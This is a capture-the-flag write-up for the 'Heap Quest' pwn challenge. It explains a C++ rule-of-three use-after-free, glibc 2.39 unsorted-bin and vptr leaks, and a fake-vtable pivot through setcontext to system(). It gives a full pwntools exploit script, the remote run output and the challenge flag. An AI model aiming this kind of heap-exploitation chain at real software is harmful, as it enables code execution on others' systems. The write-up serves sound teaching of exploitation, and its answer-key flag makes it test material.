# Heap Quest — Pwn (dynamic)

- **ID:** 57
- **Category:** pwn
- **Type:** dynamic (500 pts)
- **Author:** Al-Wasmo
- **Service:** `nc pwn-heapquest.challenges.bsides.shellmates.club 11406`
- **Provided files:** `dist.zip` (`chall`, `main.cpp`, `libc.so.6`, `libstdc++.so.6`, `libm.so.6`, `libgcc_s.so.1`, `ld-linux-x86-64.so.2`)
- **Flag:** `shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}`

The service is a tiny C++ RPG: you can recruit up to 8 heroes (Warrior, Mage, Archer), rename them, display their name, make them attack, and manage up to 16 `Chest` objects holding bytes. The challenge description gives two hints: "The appraiser only works on copies" and "Hope your chests follow the rule of three". The first tells us the appraisal function (`appraise`) works on a copy of the chest; the second points at the C++ rule of three — copy constructor, assignment operator and destructor — which the `Chest` class, owner of a raw pointer, fails to follow. The provided libc is glibc 2.39 (`Ubuntu GLIBC 2.39-0ubuntu8.9`), with PIE, full RELRO, NX, canary, tcache and safe-linking.

## A copy that frees the chest

The two classes we care about are simple:

```cpp
class Hero {
public:
    std::string name;
    int hp;
    Hero(const char *n, size_t len, int h) : name(n, len), hp(h) {}
    virtual void attack() = 0;
    virtual ~Hero() {}
};

class Chest {
public:
    char  *items = nullptr;
    size_t size  = 0;
    ~Chest() { delete[] items; }
};
```

`Chest` has no explicit copy constructor, so the compiler generates a default one that blindly copies the `items` pointer and `size`. And `appraise` happens to take its argument by value:

```cpp
void appraise(Chest c) {
    unsigned long gold = 0;
    for (size_t i = 0; i < c.size; i++)
        gold += (unsigned char)c.items[i];
    printf("The appraiser says this chest is worth %lu gold.\n", gold);
}

void appraise_chest() {
    long idx = get_chest();
    if (idx < 0) return;
    appraise(chests[idx]);   // <-- copie par valeur
}
```

When `appraise_chest()` runs, a copy `c` shares the `items` pointer with `chests[idx]`. At the end of the call, the copy's destructor runs `delete[] c.items`. The buffer is freed, but `chests[idx].items` is never set back to `NULL`. The disassembly of `appraise_chest()` confirms it: after summing the bytes, it loads the copied pointer and calls `operator delete[]` on it without touching the array slot. That leaves a use-after-free: `chests[idx]` still points into freed memory, and both `open_chest` (read) and `fill_chest` (write) keep operating on that dead pointer.

## Heroes, the vptr and the party vector

Heroes are polymorphic objects. A `Hero` instance is `0x30` bytes, allocated with `new` (a `0x40` chunk). At offset `0x00` sits the vptr (`vtable for Warrior + 0x10`, for example), at `0x08` the `std::string name` object (pointer, length, SSO buffer), and at `0x28` the `int hp`. For names of 15 characters or fewer, libstdc++ uses Small String Optimization: the string pointer points inside the object, specifically at `hero + 0x18`.

The `attack` option performs a standard virtual call:

```asm
mov  rdi, rax        ; rdi = pointeur du héros
mov  rax, [rax]      ; rax = vptr
call [rax]           ; appelle la première entrée de la vtable
```

Controlling the contents of the `Hero` object therefore means controlling its vptr and the function being called.

## First leak: the unsorted bin

Chest sizes are restricted to between `0x410` and `0x800`. A `0x410` allocation yields a `0x420` chunk, too large for tcache (capped at `0x410`), so once freed it lands in the unsorted bin. There is a classic trap though: if the freed chunk is the last one allocated, it sits next to the top chunk and `free` merges it into the top, giving us no `main_arena` pointer at all.

So we first allocate two chests of size `0x410`: chest 0 is the target, chest 1 is a guard that stays allocated. Calling `appraise(0)` frees chest 0's chunk into the unsorted bin without merging it with the top. Its first two qwords now hold `fd` and `bk`, both pointing at the unsorted bin address `libc_base + 0x204b20`. Reading through `open_chest(0)` on the UAF pointer exposes them:

```text
leak1[:32] = 206b2a250b7f0000 206b2a250b7f0000 ...
q0, q1     = 0x7f0b252a6b20 0x7f0b252a6b20
libc_base  = q0 - 0x204b20 = 0x7f0b250a2000
```

The libc base is now known.

## The hero moves into the freed chunk

We recruit a hero, say a Warrior named `AAAA`. Allocating the `Hero` object asks for `0x30` bytes (a `0x40` chunk). malloc then carves the `0x420` chunk sitting in the unsorted bin and returns its start: the `Hero` object lands exactly at the address of `chests[0].items`. Since chest 0 still points there, `open_chest(0)` now reads the C++ object:

```text
leak2[:0x60] =
  offset 0x00 : vptr        = base_PIE + 0x5c18   (vtable for Warrior + 0x10)
  offset 0x08 : ptr chaîne  = hero + 0x18         (SSO)
  offset 0x10 : longueur    = 4
  offset 0x18 : "AAAA"
  offset 0x28 : hp          = 0x78
  offset 0x40 : party->members[0] = hero
```

Two bases fall out at once: `pie_base = vptr - 0x5c18`, and the exact heap address of the object, `hero = ptr_chaine - 0x18`. We can therefore build a fake vtable and a context at known addresses.

One detail matters later: the `0x410`-byte buffer of chest 0 covers not only the hero's chunk (`0x40` bytes) but also the next chunk, which is the internal array of `std::vector<Hero *> party->members`. That array lives at `hero + 0x40` and holds the pointer to the hero. When `fill_chest` overwrites the whole buffer, we must write `hero` back at offset `0x40` so `get_hero()` does not break.

## Hijacking attack() with setcontext

We craft a `0x410`-byte payload written at address `hero` through `fill_chest(0)`. The plan is to place a fake vtable at `hero + 0x300` holding the address of `setcontext` (`libc_base + 0x4a960`), and make the object's vptr at offset 0 point to `hero + 0x300`. At offset `0x40`, we restore the `hero` pointer to preserve the vector.

The virtual call will then pass `rdi = hero` to `setcontext`. That function reads its fields at fixed offsets in a `ucontext_t`: `+0x68` is the future `rdi` (set to `hero + 0x380`, where the command will live), `+0xa0` the new `rsp` (`hero + 0x288`), `+0xa8` the new `rip` (`system`), `+0xe0` a pointer to a readable `fpstate` area (`hero + 0x180`), and `+0x1c0` a valid `mxcsr` value (`0x1f80`). At `hero + 0x380` we write `"cat flag.txt\0"`, and at `hero + 0x288` we put the address of `_exit` as the return address of `system`.

Choosing option 4 (`Attack`) with index 0 yields the following path:

```text
attack() :
  rdi = hero
  rax = [hero]        = hero + 0x300
  call [rax]          = setcontext(rdi = hero)
```

`setcontext` restores the registers from our `ucontext` and jumps to `system` with `rdi = "cat flag.txt"`, which prints the flag. `system` returns into `_exit`, ending the process cleanly without running the heap consistency checks our overflow corrupted.

One alignment detail is worth calling out, because it cost us a first failed attempt. With `rsp = hero + 0x280`, the program crashed inside `system` on `movaps %xmm0, 0x50(%rsp)`. The x86-64 ABI indeed expects `rsp % 16 == 8` at function entry, because `call` pushes an 8-byte return address. When jumping to `system` via `setcontext`, the stack pointer must therefore be congruent to 8 modulo 16: `hero + 0x288` works (0x288 % 16 = 8) and the exploit succeeds.

## The complete exploit

The script `solve.py` chains all these steps, with a local mode that extracts `dist.zip` if needed and a remote mode. It also asserts that `party->members[0]` really equals `hero` before sending the payload. Here it is in full:

```python
#!/usr/bin/env python3
"""
Exploit Heap Quest (pwn, BSides Algiers 2k26) — glibc 2.39 / C++ Rule of Three.

Principe :
  1. appraise(Chest c) reçoit un Chest par valeur. Le constructeur de copie par
     défaut copie le pointeur items, puis le destructeur du paramètre fait
     delete[] c.items sans que chests[idx].items soit remis à NULL -> UAF.
  2. Un chunk de taille 0x410 (chunk 0x420) libéré part dans l'unsorted bin :
     open_chest() sur le pointeur mort donne un leak de main_arena -> base libc.
  3. Recruter un héros fait allouer son objet (chunk 0x40) dans le chunk libéré :
     chests[0].items et l'objet Hero partagent la même adresse. open_chest()
     fuit alors le vptr (base PIE) et le pointeur SSO de std::string (adresse
     exacte du héros dans le tas).
  4. On écrase l'objet Hero via fill_chest() : on remplace son vptr par un faux
     vtable contenant setcontext. attack() appelle [vptr] avec rdi = héros.
     setcontext(rdi) restaure rdi/rsp/rip depuis notre ucontext et lance
     system("cat flag.txt").

Usage :
  python3 solve.py local
  python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
"""
from pwn import *
import sys, os, zipfile, tempfile

context.arch = 'amd64'
context.log_level = 'info'

# Offsets pour la libc fournie (GNU C Library Ubuntu GLIBC 2.39-0ubuntu8.9)
UNSORTED_OFF   = 0x204b20   # fd/bk d'un chunk unsorted = main_arena + 0x60
WARRIOR_VT_OFF = 0x5c18     # vtable for Warrior + 0x10
SETCONTEXT_OFF = 0x4a960
SYSTEM_OFF     = 0x58750
EXIT_OFF       = 0xee300    # _exit


def start(target):
    if target == 'local':
        here = os.path.dirname(os.path.abspath(__file__))
        if os.path.exists(os.path.join(here, 'chall')):
            work = here
        else:
            work = tempfile.mkdtemp(prefix='heapquest_', dir='/tmp')
            with zipfile.ZipFile(os.path.join(here, 'dist.zip')) as z:
                z.extractall(work)
            os.chmod(os.path.join(work, 'chall'), 0o755)
            os.chmod(os.path.join(work, 'ld-linux-x86-64.so.2'), 0o755)
        if not os.path.exists(os.path.join(work, 'flag.txt')):
            with open(os.path.join(work, 'flag.txt'), 'w') as f:
                f.write('shellmates{LOCAL_TEST_FLAG}\n')
        return process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'], cwd=work)
    host, port = target.rsplit(':', 1)
    return remote(host, int(port))


def wait_menu(p):
    p.recvuntil(b'> ')


def new_chest(p, idx, size):
    wait_menu(p); p.sendline(b'5')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Size: '); p.sendline(str(size).encode())
    p.recvuntil(b'Chest placed.\n')


def open_chest(p, idx, size):
    wait_menu(p); p.sendline(b'6')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    data = p.recvn(size)
    p.recvuntil(b'\n')
    return data


def appraise(p, idx):
    wait_menu(p); p.sendline(b'8')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'gold.\n')


def recruit(p, cls, name):
    wait_menu(p); p.sendline(b'1')
    p.recvuntil(b'Class (1. Warrior  2. Mage  3. Archer): '); p.sendline(str(cls).encode())
    p.recvuntil(b'Name length: '); p.sendline(str(len(name)).encode())
    p.recvuntil(b'Name: '); p.send(name)
    p.recvuntil(b'joined the party.\n')


def fill_chest(p, idx, data, size):
    wait_menu(p); p.sendline(b'7')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    p.send(data.ljust(size, b'\x00'))
    p.recvuntil(b'Chest filled.\n')


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    p = start(target)
    SIZE = 0x410

    # 1) Chest 0 = cible, chest 1 = garde-fou (empêche la fusion avec le top).
    new_chest(p, 0, SIZE)
    new_chest(p, 1, SIZE)

    # 2) Appraise copie le Chest par valeur et libère items -> UAF, chunk unsorted.
    appraise(p, 0)

    # 3) Fuite libc depuis le unsorted bin.
    leak = open_chest(p, 0, SIZE)
    libc_base = u64(leak[0:8]) - UNSORTED_OFF
    log.info(f'libc leak = {u64(leak[0:8]):#x} -> libc_base = {libc_base:#x}')

    # 4) Le héros (new Warrior) réutilise le début du chunk libéré de chest 0.
    recruit(p, 1, b'AAAA')

    # 5) Le contenu du héros est lisible via chest 0 : vptr (PIE) + ptr SSO (heap).
    leak2 = open_chest(p, 0, SIZE)
    vptr = u64(leak2[0x00:0x08])
    sso_ptr = u64(leak2[0x08:0x10])
    pie_base = vptr - WARRIOR_VT_OFF
    hero = sso_ptr - 0x18
    log.info(f'vptr={vptr:#x} pie_base={pie_base:#x} sso_ptr={sso_ptr:#x} hero={hero:#x}')
    assert leak2[0x40:0x48] == p64(hero), 'party->members[0] inattendu'

    # 6) ucontext + faux vtable dans le chunk du héros.
    VTABLE = 0x300
    FPSTATE = 0x180
    STACK = 0x288   # 0x288 % 16 == 8 : alignement ABI attendu à l'entrée de system()
    CMD = 0x380

    payload = bytearray(SIZE)
    def q(off, val):
        payload[off:off+8] = p64(val)

    q(0x00, hero + VTABLE)           # vptr -> faux vtable
    q(0x40, hero)                    # party->members[0], à préserver (offset 0x40)
    q(0x68, hero + CMD)              # ucontext: rdi = "cat flag.txt"
    q(0xa0, hero + STACK)            # ucontext: rsp
    q(0xa8, libc_base + SYSTEM_OFF)  # ucontext: rip = system
    q(0xe0, hero + FPSTATE)          # ucontext: fpstate lisible
    payload[0x1c0:0x1c4] = p32(0x1f80)  # ucontext: mxcsr valide
    q(STACK, libc_base + EXIT_OFF)   # retour de system -> _exit
    q(VTABLE, libc_base + SETCONTEXT_OFF)
    payload[CMD:CMD+len(b'cat flag.txt\x00')] = b'cat flag.txt\x00'

    # 7) Écraser l'objet Hero par l'UAF puis déclencher attack().
    fill_chest(p, 0, bytes(payload), SIZE)
    wait_menu(p); p.sendline(b'4')
    p.recvuntil(b'Hero index: '); p.sendline(b'0')

    out = p.recvall(timeout=5)
    print(out.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

After testing locally, we run the same script against the remote service:

```text
$ python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
[+] Opening connection to pwn-heapquest... on port 11406: Done
[*] libc leak = 0x7f09f8c4ab20 -> libc_base = 0x7f09f8a46000
[*] vptr=0x55e4aee3ec18 pie_base=0x55e4aee39000 sso_ptr=0x55e4aee522e8 hero=0x55e4aee522d0
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```

The flag comes out right after `attack()`: `setcontext` pivoted to `system("cat flag.txt")`, then `_exit` closed the process without leaving any error trail.

```text
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```
